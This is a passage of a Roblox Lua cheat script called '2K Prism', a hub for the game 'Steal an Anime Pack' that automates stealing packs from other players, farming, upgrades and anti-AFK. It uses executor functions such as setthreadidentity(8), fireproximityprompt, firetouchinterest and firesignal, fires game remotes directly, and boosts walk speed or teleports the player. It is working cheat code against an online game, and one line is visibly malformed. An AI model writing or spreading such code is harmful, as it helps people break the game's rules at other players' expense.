                                        local lightLerpFactor = 1 - (1 - 0.18) ^ (clampedDt * 60)
                                        virtualLight = virtualLight:Lerp(mousePos, lightLerpFactor)

                                        local vpCenter = vp / 2
                                        local norm = Vector2.new((mousePos.X - vpCenter.X) / vpCenter.X, (mousePos.Y - vpCenter.Y) / vpCenter.Y)
                                        local activeScale = containerScale.Scale

                                        local wave = 0.50 + 0.50 * math.sin(os.clock() * 4.5)
                                        pulseDot.BackgroundTransparency = 0.20 + 0.55 * wave

                                        for _, slab in ipairs(allSlabs) do
                                        local lagAlpha = 1 - (1 - slab.Lag) ^ (clampedDt * 60)
                                        slab.Follow = slab.Follow:Lerp(containerPos, lagAlpha)

                                        if not slab.Locked then
                                        if rimState ~= "Idle" then
                                        slab.RimStroke.Transparency = 0.05 + 0.45 * wave
                                        end
                                        slab.Blend = math.min(1, slab.Blend + clampedDt * 5)
                                        local inertia = (slab.Follow - containerPos) / activeScale
                                        local parallax = UI.Parallax and (norm * slab.Depth) or Vector2.new(0, 0)
                                        local totalOffset = (parallax + inertia) * slab.Blend

                                        if (totalOffset - slab.LastOffset).Magnitude >= 0.05 then
                                        slab.LastOffset = totalOffset
                                        slab.Root.Position = UDim2.new(
                                        slab.Base.X.Scale,
                                        slab.Base.X.Offset + totalOffset.X,
                                        slab.Base.Y.Scale,
                                        slab.Base.Y.Offset + totalOffset.Y
                                        )
                                        end
                                        end

                                        local slabAbsCentre = slab.Root.AbsolutePosition + slab.Root.AbsoluteSize / 2
                                        local slabAbsWidth = math.max(1, slab.Root.AbsoluteSize.X)

                                        if not slab.Sweeping then
                                        local specOffset = math.clamp((virtualLight.X - slabAbsCentre.X) / slabAbsWidth, -1, 1)
                                        slab.Specular.Offset = Vector2.new(specOffset, 0)
                                        end

                                        local deltaX = virtualLight.X - slabAbsCentre.X
                                        local deltaY = virtualLight.Y - slabAbsCentre.Y
                                        local angleDeg = math:deg(.atan2(deltaY, deltaX))

                                        slab.Rim.Rotation = angleDeg
                                        for _, fGrad in ipairs(slab.Fringe) do
                                        fGrad.Rotation = angleDeg
                                        end
                                        end
                                        end))

                                        -- ------------------------------------------------------------------------------
                                        -- Teardown API
                                        -- ------------------------------------------------------------------------------
                                        function UI:Destroy()
                                        pcall(function()
                                        if setthreadidentity then
                                        setthreadidentity(8) elseif setidentity then
                                        setidentity(8) elseif set_thread_identity then
                                        set_thread_identity(8) end end)
                                        mainMaid:Destroy()
                                        genv.__TwoKPrism = nil
                                        end

                                        genv.__TwoKPrism = UI

                                        container.Visible = false
                                        return UI, mainMaid, CONFIG, Themes, buildColorSequence, accentCallbacks, blurEffect, allSurfaces, currentTheme, currentColorSequence
                                        end)()

                                        -- ==============================================================================
                                        -- 2K PRISM // STEAL AN ANIME PACK - COMPLETE PRIORITY FARM & STEAL HUB
                                        -- Universe: 10701622575 // Place: 133151378618377
                                        -- Authors: cook45 & clack // 2K Scripts
                                        -- ==============================================================================

                                        local function elevate()
                                        pcall(function()
                                        if setthreadidentity then
                                        setthreadidentity(8)
                                    elseif setidentity then
                                        setidentity(8)
                                    elseif set_thread_identity then
                                        set_thread_identity(8)
                                        end
                                        end)
                                        end
                                        elevate()

                                        local Players = game:GetService("Players")
                                        local ReplicatedStorage = game:GetService("ReplicatedStorage")
                                        local RunService = game:GetService("RunService")
                                        local UserInputService = game:GetService("UserInputService")
                                        local HttpService = game:GetService("HttpService")
                                        local VirtualUser = game:GetService("VirtualUser")
                                        local Workspace = game:GetService("Workspace")

                                        local LocalPlayer = Players.LocalPlayer or Players.PlayerAdded:Wait()

                                        -- Cleanup previous execution (immune to _G vs getgenv sandboxing)
                                        local genv = (getgenv and getgenv()) or _G
                                        if genv.__2K_SAP_CLEANUP then
                                        pcall(genv.__2K_SAP_CLEANUP)
                                        end
                                        local scriptAlive = true
                                        local function isScriptAlive()
                                        return scriptAlive
                                        end
                                        local function cleanupHub()
                                        scriptAlive = false
                                        end
                                        mainMaid:GiveTask(cleanupHub)
                                        genv.__2K_SAP_CLEANUP = function()
                                        cleanupHub()
                                        pcall(function() UI:Destroy() end)
                                        end

                                        -- Game Modules (safe pcall)
                                        local function safeReq(inst)
                                        if not inst then
                                        return nil end
                                        local ok, res = pcall(require, inst)
                                        return ok and res or nil
                                        end

                                        local SharedFolder = ReplicatedStorage:WaitForChild("Shared", 10)
                                        local ConfigsFolder = SharedFolder and SharedFolder:FindFirstChild("Configs")
                                        local ModulesFolder = SharedFolder and SharedFolder:FindFirstChild("Modules")
                                        local UtilsFolder = SharedFolder and SharedFolder:FindFirstChild("Utilities")
                                        local DataReceiver = ModulesFolder and ModulesFolder:FindFirstChild("DataReceiver")

                                        local PlayerData = safeReq(DataReceiver and DataReceiver:FindFirstChild("PlayerData"))
                                        local ServerData = safeReq(DataReceiver and DataReceiver:FindFirstChild("ServerData"))
                                        local ServerClock = safeReq(ModulesFolder and ModulesFolder:FindFirstChild("ServerClock"))
                                        local PacksConfig = safeReq(ConfigsFolder and ConfigsFolder:FindFirstChild("PacksConfig"))
                                        local CharacterConfig = safeReq(ConfigsFolder and ConfigsFolder:FindFirstChild("CharacterConfig"))
                                        local StageConfig = safeReq(ConfigsFolder and ConfigsFolder:FindFirstChild("StageConfig"))
                                        local BaseUpgradeConfig = safeReq(ConfigsFolder and ConfigsFolder:FindFirstChild("BaseUpgradeConfig"))
                                        local TreadmillConfig = safeReq(ConfigsFolder and ConfigsFolder:FindFirstChild("TreadmillConfig"))
                                        local LuckMachineConfig = safeReq(ConfigsFolder and ConfigsFolder:FindFirstChild("LuckMachineConfig"))
                                        local TowerConfig = safeReq(ConfigsFolder and ConfigsFolder:FindFirstChild("TowerConfig"))
                                        local RebirthUtil = safeReq(UtilsFolder and UtilsFolder:FindFirstChild("RebirthUtil"))
                                        local SafeZoneUtil = safeReq(UtilsFolder and UtilsFolder:FindFirstChild("SafeZoneUtil"))
                                        local PlacementUtil = safeReq(UtilsFolder and UtilsFolder:FindFirstChild("PlacementUtil"))
                                        local PlotUtil = safeReq(UtilsFolder and UtilsFolder:FindFirstChild("PlotUtil"))

                                        -- Direct Remotes Lookup
                                        local RemotesFolder = ReplicatedStorage:WaitForChild("Remotes", 10)
                                        local function getRemote(ns, name)
                                        local f = RemotesFolder and RemotesFolder:FindFirstChild(ns)
                                        return f and f:FindFirstChild(name) or nil
                                        end

                                        local R_TreadmillAutoTap = getRemote("Treadmill", "AutoTap")
                                        local R_TreadmillBoost = getRemote("Treadmill", "Boost")
                                        local R_TreadmillJoin = getRemote("Treadmill", "JoinShared")
                                        local R_TreadmillExit = getRemote("Treadmill", "ExitRequest")
                                        local R_TreadmillUpgrade = getRemote("Treadmill", "Upgrade")

                                        local R_PacksOpenOwned = getRemote("Packs", "OpenOwned")
                                        local R_PacksPlaceOwned = getRemote("Packs", "PlaceOwned")
                                        local R_PacksEquipBest = getRemote("Packs", "EquipBest")
                                        local R_PacksCarryAction = getRemote("Packs", "CarryAction")

                                        local R_EconomySellItems = getRemote("Economy", "SellItems")
                                        local R_BaseUpgradePurchase = getRemote("BaseUpgrade", "Purchase")
                                        local R_LuckUpgrade = getRemote("LuckMachine", "Upgrade")
                                        local R_RebirthRequest = getRemote("Rebirth", "Request")

                                        local R_MutateMerge = getRemote("Mutate", "Merge")
                                        local R_MutateMergeAll = getRemote("Mutate", "MergeAll")
                                        local R_MutateFuse = getRemote("Mutate", "Fuse")

                                        local R_TowersStart = getRemote("Towers", "Start")
                                        local R_TowersSetAuto = getRemote("Towers", "SetAuto")
                                        local R_TowersExit = getRemote("Towers", "Exit")
                                        local R_TowersEvent = getRemote("Towers", "Event")

                                        local R_DailyClaim = getRemote("Daily", "Claim")
                                        local R_OfflineClaim = getRemote("Offline", "Claim")
                                        local R_BatSwing = getRemote("Bat", "Swing")
                                        local R_CodesRedeem = getRemote("Codes", "Redeem")

                                        -- Rarity Table
                                        local RARITY_RANK = (PacksConfig and PacksConfig.RarityRank) or {
                                        Common = 1, Uncommon = 2, Rare = 3, Epic = 4, Legendary = 5,
                                        Mythical = 6, Cosmic = 7, Divine = 8, Omniversal = 9, Eternal = 10,
                                        Primordial = 11, Exclusive = 12, Godlike = 13, Absolute = 14,
                                        ["???"] = 15, Immortal = 16, Supreme = 17, Divinity = 18,
                                        }
                                        local RARITY_OPTIONS = {
                                        "Common", "Uncommon", "Rare", "Epic", "Legendary", "Mythical",
                                        "Cosmic", "Divine", "Omniversal", "Eternal", "Primordial", "Exclusive",
                                        "Godlike", "Absolute", "???", "Immortal", "Supreme", "Divinity",
                                        }
                                        local STAGE_OPTIONS = {
                                        "All", "Stage1", "Stage2", "Stage3", "Stage4", "Stage5", "Stage6", "Stage7",
                                        "Stage8", "Stage9", "Stage10", "Stage11", "Stage12", "Stage13", "Stage14",
                                        }
                                        local MUTATION_FILTER_OPTIONS = {
                                        "Any", "Any Mutated", "Gold", "Emerald", "Diamond", "Cursed", "Glitched", "Transcendent", "Mystic",
                                        }
                                        local TOWER_STAGE_OPTIONS = {
                                        "Stage1", "Stage2", "Stage3", "Stage4", "Stage5", "Stage6",
                                        "Stage7", "Stage8", "Stage9", "Stage10", "Stage11",
                                        }

                                        -- Persistent Hub Settings
                                        local SETTINGS_FILE = "2KPrism/steal_anime_pack_config.json"
                                        local S = {
                                        -- FARM & STEAL
                                        AutoStealPacks = false,
                                        StealMode = "Best Value", -- "Best Value", "Nearest", "Specific Stage"
                                        SelectedStage = "All",
                                        MinStealRarity = "Common",
                                        MutationFilter = "Any",
                                        MoveMode = "Legit Walk", -- "Legit Walk", "Fast Walk"
                                        NoWarpSafe = true,
                                        SafeStageOnly = true,

                                        -- BASE & TRAINING
                                        AutoPlacePacks = false,
                                        AutoOpenPacks = false,
                                        AutoClaimCash = true,
                                        AutoEquipBest = false,
                                        AutoTrainTreadmill = false,
                                        AutoTreadmillTap = true,
                                        AutoTreadmillBoost = true,
                                        BoostDelayMs = 80,

                                        -- EVENTS & COMBAT
                                        AutoEventDrops = true,
                                        AutoBatHit = false,
                                        BatRange = 18,

                                        -- UPGRADES & ECONOMY
                                        AutoUpgradeTreadmill = false,
                                        AutoUpgradeBase = false,
                                        AutoUpgradeLuck = false,
                                        LuckUpgradeMode = "One",
                                        AutoRebirth = false,
                                        AutoMergePacks = false,
                                        AutoFuseMutate = false,
                                        AutoSellLowUnits = false,
                                        SellMaxRarity = "Rare",
                                        AutoClaimRewards = false,

                                        -- TOWER
                                        SelectedTower = "Stage1",
                                        AutoTower = false,

                                        -- ESP & AFK
                                        AntiAFK = true,
                                        EspPacks = false,
                                        EspMinRarity = "Epic",
                                        EspPlots = false,
                                        }

                                        pcall(function()
                                        if isfile and isfile(SETTINGS_FILE) then
                                        local ok, raw = pcall(readfile, SETTINGS_FILE)
                                        if ok and raw and raw ~= "" then
                                        local dec = HttpService:JSONDecode(raw)
                                        if type(dec) == "table" then
                                        for k, v in pairs(dec) do
                                        if S[k] ~= nil then
                                        S[k] = v end
                                        end
                                        if S.MoveMode ~= "Legit Walk" and S.MoveMode ~= "Fast Walk" then
                                        S.MoveMode = "Legit Walk"
                                        end
                                        end
                                        end
                                        end
                                    end)

                                    local savePending = false
                                    local function saveSettings()
                                        if savePending or not writefile then
                                        return end
                                        savePending = true
                                        task.delay(0.4, function()
                                        savePending = false
                                        pcall(function()
                                        if makefolder and isfolder and not isfolder("2KPrism") then
                                        makefolder("2KPrism")
                                        end
                                        writefile(SETTINGS_FILE, HttpService:JSONEncode(S))
                                        end)
                                        end)
                                        end

                                        -- Character & Data Helpers
                                        local function getChar()
                                        return LocalPlayer.Character
                                        end
                                        local function getRoot(char)
                                        char = char or getChar()
                                        return char and char:FindFirstChild("HumanoidRootPart")
                                        end
                                        local function getHum(char)
                                        char = char or getChar()
                                        return char and char:FindFirstChildOfClass("Humanoid")
                                        end

                                        local function getCash()
                                        if PlayerData then
                                        local c = tonumber(PlayerData.Get("Cash"))
                                        if c then
                                        return c end
                                        end
                                        return 0
                                        end

                                        local function getSpeed()
                                        if PlayerData then
                                        local s = tonumber(PlayerData.Get("Speed"))
                                        if s then
                                        return s end
                                        end
                                        return 0
                                        end

                                        local function getRarityRank(r)
                                        return RARITY_RANK[r] or 1
                                        end

                                        local function isStealingNow()
                                        if ServerData then
                                        local st = ServerData.Get("Stealing")
                                        if type(st) == "table" and type(st[tostring(LocalPlayer.UserId)]) == "table" then
                                        return true
                                        end
                                        end
                                        local char = getChar()
                                        if char then
                                        for _, c in ipairs(char:GetChildren()) do
                                        if not c:IsA("Tool") and c:IsA("Model") and c:GetAttribute("PackId") then
                                        return true
                                        end
                                        end
                                        end
                                        return false
                                        end

                                        local function isTrainingOnTreadmill()
                                        local attr = (TreadmillConfig and TreadmillConfig.Training and TreadmillConfig.Training.PlayerAttributeName) or "TrainingOnTreadmill"
                                        return LocalPlayer:GetAttribute(attr) ~= nil
                                        end

                                        local function exitTreadmillIfNeeded()
                                        if isTrainingOnTreadmill() then
                                        if R_TreadmillExit then
                                        pcall(function() R_TreadmillExit:FireServer() end)
                                        end
                                        local deadline = os.clock() + 0.9
                                        while os.clock() < deadline and isTrainingOnTreadmill() do
                                        task.wait(0.05)
                                        end
                                        task.wait(0.25)
                                        end
                                        end

                                        local cachedMyPlot = nil
                                        local function getMyPlot()
                                        if cachedMyPlot and cachedMyPlot.Parent then
                                        local sign = cachedMyPlot:FindFirstChild("Sign")
                                        if sign then
                                        for _, d in ipairs(sign:GetDescendants()) do
                                        if d:IsA("TextLabel") and string.find(d.Text, LocalPlayer.Name, 1, true) then
                                        return cachedMyPlot
                                        end
                                        end
                                        end
                                        end
                                        if PlotUtil and PlotUtil.GetPlotByUserId then
                                        local ok, pData = pcall(PlotUtil.GetPlotByUserId, LocalPlayer.UserId)
                                        if ok and pData and pData.Name then
                                        local slot = Workspace:FindFirstChild("Plots") and Workspace.Plots:FindFirstChild(tostring(pData.Name))
                                        if slot then
                                        cachedMyPlot = slot
                                        return slot
                                        end
                                        end
                                        end
                                        local plots = Workspace:FindFirstChild("Plots")
                                        if plots then
                                        for _, p in ipairs(plots:GetChildren()) do
                                        local sign = p:FindFirstChild("Sign")
                                        if sign then
                                        for _, d in ipairs(sign:GetDescendants()) do
                                        if d:IsA("TextLabel") and string.find(d.Text, LocalPlayer.Name, 1, true) then
                                        cachedMyPlot = p
                                        return p
                                        end
                                        end
                                        end
                                        end
                                    end
                                    return nil
                                end

                                local function getSafeHomePos()
                                    local plot = getMyPlot()
                                    local pm = plot and plot:FindFirstChild("PlotModel")
                                    local sp = pm and pm:FindFirstChild("SpawnPoint")
                                    if sp and sp:IsA("BasePart") then
                                        return sp.Position + Vector3.new(0, 3.5, 0)
                                    end
                                    local g = Workspace:FindFirstChild("Game")
                                    local sz = g and g:FindFirstChild("SafeZone")
                                    if sz and sz:IsA("BasePart") then
                                        return sz.Position + Vector3.new(0, 4, 0)
                                    end
                                    return nil
                                end

                                local function isInSafeZone()
                                    local char = getChar()
                                    if SafeZoneUtil and SafeZoneUtil.ContainsCharacter and char then
                                        local ok, inside = pcall(SafeZoneUtil.ContainsCharacter, char)
                                        if ok and inside then
                                        return true end
                                        end
                                        local root = getRoot(char)
                                        local g = Workspace:FindFirstChild("Game")
                                        local sz = g and g:FindFirstChild("SafeZone")
                                        if root and sz and sz:IsA("BasePart") then
                                        local localP = sz.CFrame:PointToObjectSpace(root.Position)
                                        local half = sz.Size * 0.5
                                        return math.abs(localP.X) <= half.X and math.abs(localP.Z) <= half.Z
                                        end
                                        return false
                                    end

                                    local function getModelPos(m)
                                        if not m or not m.Parent then
                                        return nil end
                                        if m:IsA("BasePart") then
                                        return m.Position end
                                        local rp = m:FindFirstChild("Primary") or m.PrimaryPart or m:FindFirstChild("HumanoidRootPart")
                                        if rp and rp:IsA("BasePart") then
                                        return rp.Position end
                                        local ok, pv = pcall(function()
                                        return m:GetPivot() end)
                                        return ok and pv and pv.Position or nil
                                        end

                                        local WALK_STEP_NAME = "2K_SAP_LegitWalk"
                                        local activeWalkGoal = nil
                                        local activeWalkStopRadius = 3.5
                                        local activeWalkIsFinal = false
                                        local manualMoveTarget = nil
                                        local steerSide = 1
                                        local steerUntil = 0
                                        local lastWalkCheckAt = 0
                                        local lastWalkPos = nil

                                        local function stopWalk()
                                        activeWalkGoal = nil
                                        activeWalkIsFinal = false
                                        local char = getChar()
                                        local hum = getHum(char)
                                        local root = getRoot(char)
                                        if hum then
                                        pcall(function() hum:Move(Vector3.zero, false) end)
                                        end
                                        if root then
                                        pcall(function()
                                        local v = root.AssemblyLinearVelocity
                                        root.AssemblyLinearVelocity = Vector3.new(0, v.Y, 0)
                                        end)
                                        end
                                        end

                                        RunService:BindToRenderStep(WALK_STEP_NAME, Enum.RenderPriority.Character.Value - 1, function()
                                        if not isScriptAlive() then
                                        pcall(RunService.UnbindFromRenderStep, RunService, WALK_STEP_NAME)
                                        return
                                        end
                                        if not activeWalkGoal then
                                        return end
                                        local char = getChar()
                                        local root = getRoot(char)
                                        local hum = getHum(char)
                                        if not root or not hum or hum.Health <= 0 then
                                        activeWalkGoal = nil
                                        return
                                        end
                                        local flat = Vector3.new(activeWalkGoal.X - root.Position.X, 0, activeWalkGoal.Z - root.Position.Z)
                                        if flat.Magnitude <= activeWalkStopRadius then
                                        if activeWalkIsFinal then
                                        activeWalkGoal = nil
                                        activeWalkIsFinal = false
                                        local v = root.AssemblyLinearVelocity
                                        root.AssemblyLinearVelocity = Vector3.new(0, v.Y, 0)
                                        end
                                        hum:Move(Vector3.zero, false)
                                        return
                                        end
                                        local dir = flat.Unit
                                        if os.clock() < steerUntil then
                                        local perp = Vector3.new(-dir.Z, 0, dir.X) * steerSide
                                        dir = (dir * 0.45 + perp * 0.89).Unit
                                        end
                                        hum:Move(dir, false)
                                        end)

                                        mainMaid:GiveTask(function()
                                        activeWalkGoal = nil
                                        manualMoveTarget = nil
                                        pcall(RunService.UnbindFromRenderStep, RunService, WALK_STEP_NAME)
                                        stopWalk()
                                        end)

                                        local function computeSafeWalkGoal(rootPos, targetPos, homePos)
                                        -- Gateway between SafeZone (X <= 1192) and Stage corridor (X >= 1205) is open across Z in [-425, -305]
                                        if rootPos.X < 1192 and targetPos.X > 1205 and (rootPos.Z < -420 or rootPos.Z > -310) then
                                        return Vector3.new(1184, rootPos.Y, math.clamp(targetPos.Z, -410, -320)), false
                                        end
                                        if rootPos.X > 1205 and targetPos.X < 1192 and (rootPos.Z < -420 or rootPos.Z > -310) then
                                        return Vector3.new(1184, rootPos.Y, math.clamp(rootPos.Z, -410, -320)), false
                                        end
                                        return targetPos, true
                                        end

                                        local function moveToPos(targetPos, stopDist, check3D)
                                        local char = getChar()
                                        local root = getRoot(char)
                                        local hum = getHum(char)
                                        if not root or not hum or not targetPos then
                                        activeWalkGoal = nil
                                        return false
                                        end

                                        stopDist = stopDist or 4.5
                                        local flatDelta = Vector3.new(targetPos.X - root.Position.X, 0, targetPos.Z - root.Position.Z)
                                        local flatDist = flatDelta.Magnitude
                                        local fullDist = (targetPos - root.Position).Magnitude
                                        local reached = check3D and (fullDist <= stopDist) or (flatDist <= stopDist and math.abs(targetPos.Y - root.Position.Y) <= 18)
                                        if reached then
                                        stopWalk()
                                        return true
                                        end

                                        exitTreadmillIfNeeded()

                                        -- Walk-only modes: Legit Walk (genuine SpeedController speed) or Fast Walk
                                        if S.MoveMode == "Fast Walk" and hum.WalkSpeed < 95 then
                                        hum.WalkSpeed = 95
                                        end
                                        local goal, isFinal = computeSafeWalkGoal(root.Position, targetPos, getSafeHomePos())
                                        activeWalkIsFinal = isFinal
                                        activeWalkStopRadius = isFinal and math.max(1.5, stopDist - 0.3) or 2.5
                                        activeWalkGoal = goal
                                        local now = os.clock()
                                        if now - lastWalkCheckAt >= 0.45 then
                                        lastWalkCheckAt = now
                                        if lastWalkPos and (root.Position - lastWalkPos).Magnitude < 1.3 and flatDist > stopDist + 1 then
                                        hum.Jump = true
                                        steerSide = -steerSide
                                        steerUntil = now + 0.55
                                        end
                                        lastWalkPos = root.Position
                                        end
                                        return false
                                        end

                                        local function handleManualMove(pos)
                                        if not pos then
                                        return end
                                        if not S.NoWarpSafe then
                                        local root = getRoot()
                                        if root then
                                        stopWalk()
                                        root.AssemblyLinearVelocity = Vector3.zero
                                        root.CFrame = CFrame.new(pos + Vector3.new(0, 3, 0))
                                        return
                                        end
                                        end
                                        manualMoveTarget = pos
                                        UI:SetStatus("กำลังเดินไปยังเป้าหมายที่เลือก...")
                                        end

                                        local function touchPart(part)
                                        local root = getRoot()
                                        if not root or not part or not part:IsA("BasePart") then
                                        return end
                                        if (part.Position - root.Position).Magnitude > 18 then
                                        return end
                                        if firetouchinterest then
                                        pcall(firetouchinterest, root, part, 0)
                                        pcall(firetouchinterest, root, part, 1)
                                        end
                                        end

                                        local function triggerPrompt(prompt, checkAbortFn)
                                        if not prompt or not prompt:IsA("ProximityPrompt") or not prompt.Enabled then
                                        return false end
                                        local root = getRoot()
                                        local prParent = prompt.Parent
                                        local prPos = (prParent and prParent:IsA("Attachment") and prParent.WorldPosition)
                                        or (prParent and prParent:IsA("BasePart") and prParent.Position)
                                        local maxReach = tonumber(prompt:GetAttribute("ProxyReach")) or prompt.MaxActivationDistance or 10
                                        if root and prPos and (prPos - root.Position).Magnitude > (maxReach + 1.5) then
                                        return false
                                        end
                                        stopWalk()
                                        task.wait(0.12)
                                        local hold = prompt.HoldDuration or 0
                                        if hold <= 0.05 and fireproximityprompt then
                                        pcall(fireproximityprompt, prompt)
                                        return true
                                    elseif prompt.InputHoldBegin then
                                        local trigFired = false
                                        local conn = prompt.Triggered:Once(function()
                                        trigFired = true end)
                                        pcall(function() prompt:InputHoldBegin() end)
                                        local deadline = os.clock() + hold + 0.65
                                        while os.clock() < deadline and isScriptAlive() do
                                        if trigFired or not prompt.Parent or not prompt.Enabled then
                                        break end
                                        if checkAbortFn and checkAbortFn() then
                                        break end
                                        local rNow = getRoot()
                                        local hNow = getHum()
                                        if rNow and hNow and prParent then
                                        local curP = (prParent:IsA("Attachment") and prParent.WorldPosition) or (prParent:IsA("BasePart") and prParent.Position)
                                        if curP then
                                        local fd = Vector3.new(curP.X - rNow.Position.X, 0, curP.Z - rNow.Position.Z)
                                        if fd.Magnitude > 4.5 and fd.Magnitude <= maxReach + 4 then
                                        hNow:Move(fd.Unit, false)
                                    else
                                        hNow:Move(Vector3.zero, false)
                                        end
                                        end
                                        end
                                        task.wait(0.05)
                                        end
                                        pcall(function() prompt:InputHoldEnd() end)
                                        if conn then
                                        conn:Disconnect() end
                                        return trigFired
                                    elseif fireproximityprompt then
                                        pcall(fireproximityprompt, prompt)
                                        return true
                                        end
                                        return false
                                        end

                                        -- Get Stage Packs Filtered & Ranked
                                        local packBackoff = {}
                                        local function getPackInfoFromModel(packModel)
                                        local pName = packModel.Name
                                        local info = PacksConfig and PacksConfig.Get and PacksConfig.Get(pName) or (PacksConfig and PacksConfig.Packs and PacksConfig.Packs[pName])
                                        local rarity = (info and info.Rarity) or packModel:GetAttribute("Rarity")
                                        local stageName = packModel.Parent and packModel.Parent.Parent and packModel.Parent.Parent.Name or "Stage1"
                                        if not rarity and StageConfig and StageConfig.Stages and StageConfig.Stages[stageName] then
                                        rarity = StageConfig.Stages[stageName].Rarity
                                        end
                                        rarity = rarity or "Common"
                                        local mut = packModel:GetAttribute("Mutation")
                                        local stageNum = tonumber(string.match(stageName, "%d+")) or 1
                                        return {
                                        model = packModel,
                                        name = pName,
                                        stage = stageName,
                                        stageNum = stageNum,
                                        rarity = rarity,
                                        rank = getRarityRank(rarity),
                                        mutation = mut,
                                        }
                                        end

                                        local function findBestStealablePack(rootPos)
                                        local g = Workspace:FindFirstChild("Game")
                                        local packsFolder = g and g:FindFirstChild("Packs")
                                        if not packsFolder then
                                        return nil end

                                        local now = os.clock()
                                        local minRank = getRarityRank(S.MinStealRarity)
                                        local bestEntry, bestScore = nil, -math.huge

                                        local mySpeed = math.max(900, getSpeed())
                                        local function scanStageFolder(stFolder)
                                        local stCfg = StageConfig and StageConfig.Stages and StageConfig.Stages[stFolder.Name]
                                        if S.SafeStageOnly and S.StealMode ~= "Specific Stage" and S.SelectedStage == "All" then
                                        local recSpd = stCfg and tonumber(stCfg.RecommendedSpeed) or 0
                                        if recSpd > mySpeed * 1.15 and stFolder.Name ~= "Stage1" then
                                        return
                                        end
                                        end
                                        local sp = stFolder:FindFirstChild("SpawnedPacks")
                                        if not sp then
                                        return end
                                        local enemy = stFolder:FindFirstChild("Enemy")
                                        local enemyPos = enemy and getModelPos(enemy) or nil
                                        for _, m in ipairs(sp:GetChildren()) do
                                        if m:IsA("Model") and m.Name ~= "PackAreaRock" and now >= (packBackoff[m] or 0) then
                                        local stealPrompt = m:FindFirstChild("StealPrompt", true)
                                        if stealPrompt and stealPrompt:IsA("ProximityPrompt") and stealPrompt.Enabled then
                                        local info = getPackInfoFromModel(m)
                                        if info.rank >= minRank then
                                        local mutOk = true
                                        if S.MutationFilter == "Any Mutated" then
                                        mutOk = (info.mutation ~= nil and info.mutation ~= "")
                                    elseif S.MutationFilter ~= "Any" then
                                        mutOk = (info.mutation == S.MutationFilter)
                                        end
                                        if mutOk then
                                        local prParent = stealPrompt.Parent
                                        local pos = (prParent and prParent:IsA("Attachment") and prParent.WorldPosition)
                                        or (prParent and prParent:IsA("BasePart") and prParent.Position)
                                        or getModelPos(m)
                                        if pos then
                                        local dist = (pos - rootPos).Magnitude
                                        local enemyPenalty = (enemyPos and (enemyPos - pos).Magnitude < 18) and 2500 or 0
                                        local score
                                        if S.StealMode == "Nearest" then
                                        score = -dist - enemyPenalty
                                    else
                                        score = (info.rank * 1000) + (info.stageNum * 100) + (info.mutation and 500 or 0) - (dist * 0.01) - enemyPenalty
                                        end
                                        if score > bestScore then
                                        bestScore = score
                                        info.prompt = stealPrompt
                                        info.pos = pos
                                        bestEntry = info
                                        end
                                        end
                                        end
                                        end
                                    end
                                end
                            end
                        end

                        if S.StealMode == "Specific Stage" and S.SelectedStage ~= "All" then
                            local st = packsFolder:FindFirstChild(S.SelectedStage)
                            if st then
                                scanStageFolder(st) end
                            else
                                for _, st in ipairs(packsFolder:GetChildren()) do
                                    if S.SelectedStage == "All" or st.Name == S.SelectedStage then
                                        scanStageFolder(st)
                                    end
                                end
                            end
                            return bestEntry
                        end

                        -- Find Placement Position inside AnimeArea
                        local function findFreePlotPosition(skipCount)
                            local plot = getMyPlot()
                            if not plot or not plot:FindFirstChild("PlotModel") then
                                return nil end
                                local pm = plot.PlotModel
                                local area = pm:FindFirstChild("AnimeArea")
                                if not area or not area:IsA("BasePart") then
                                    return nil end

                                    local placed = pm:FindFirstChild("PlacedPacks")
                                    local existing = {}
                                    if placed then
                                        for _, m in ipairs(placed:GetChildren()) do
                                        local p = getModelPos(m)
                                        if p then
                                        table.insert(existing, p) end
                                        end
                                        end

                                        local halfX = math.max(2, area.Size.X * 0.5 - 3)
                                        local halfZ = math.max(2, area.Size.Z * 0.5 - 3)
                                        local step = 5.5
                                        local validSlots = {}
                                        local candidates = {}

                                        for lx = -halfX, halfX, step do
                                        for lz = -halfZ, halfZ, step do
                                        local worldPos = (area.CFrame * CFrame.new(lx, 0, lz)).Position
                                        local worldFlat = Vector3.new(worldPos.X, area.Position.Y + area.Size.Y * 0.5, worldPos.Z)
                                        local ok = true
                                        for _, ep in ipairs(existing) do
                                        if (Vector2.new(ep.X, ep.Z) - Vector2.new(worldFlat.X, worldFlat.Z)).Magnitude < 7.0 then
                                        ok = false
                                        break
                                        end
                                        end
                                        if ok then
                                        table.insert(validSlots, worldFlat)
                                    else
                                        table.insert(candidates, worldFlat)
                                        end
                                        end
                                        end
                                        if #validSlots > 0 then
                                        local idx = ((skipCount or 0) % #validSlots) + 1
                                        return validSlots[idx]
                                        end
                                        return #candidates > 0 and candidates[math.random(1, #candidates)] or area.Position
                                    end

                                    -- Auto X2/X4 Treadmill Boost Popup Clicker (fires Detector.Activated on TreadmillBoostPopup)
                                    local TreadmillBoostPopupMod = nil
                                    pcall(function()
                                        local uiMod = ReplicatedStorage:FindFirstChild("UI")
                                        local mods = uiMod and uiMod:FindFirstChild("Modules")
                                        local tbp = mods and mods:FindFirstChild("TreadmillBoostPopup")
                                        if tbp and tbp:IsA("ModuleScript") then
                                        TreadmillBoostPopupMod = require(tbp)
                                        end
                                    end)

                                    local lastBoostClickAt = 0
                                    local function clickTreadmillBoostPopup()
                                        if not isScriptAlive() or not S.AutoTreadmillBoost or not isTrainingOnTreadmill() then
                                        return end
                                        local ui = TreadmillBoostPopupMod and TreadmillBoostPopupMod.UI
                                        if not (ui and ui.Enabled) then
                                        return end
                                        local det = ui:FindFirstChild("Detector", true)
                                        if not det then
                                        return end
                                        local now = os.clock()
                                        if now - lastBoostClickAt < 0.2 then
                                        return end
                                        lastBoostClickAt = now
                                        pcall(function()
                                        if firesignal then
                                        firesignal(det.Activated)
                                    elseif getconnections then
                                        for _, c in ipairs(getconnections(det.Activated)) do
                                        pcall(function() c:Fire() end)
                                        end
                                        end
                                        end)
                                        end

                                        if TreadmillBoostPopupMod and TreadmillBoostPopupMod.UI then
                                        mainMaid:GiveTask(TreadmillBoostPopupMod.UI:GetPropertyChangedSignal("Enabled"):Connect(function()
                                        if not isScriptAlive() or not S.AutoTreadmillBoost then
                                        return end
                                        if TreadmillBoostPopupMod.UI.Enabled then
                                        local delaySec = math.max(0.05, (S.BoostDelayMs or 80) / 1000)
                                        task.delay(delaySec, clickTreadmillBoostPopup)
                                        end
                                        end))
                                        end

                                        -- Anti-AFK
                                        mainMaid:GiveTask(LocalPlayer.Idled:Connect(function()
                                        if S.AntiAFK then
                                        pcall(function()
                                        VirtualUser:CaptureController()
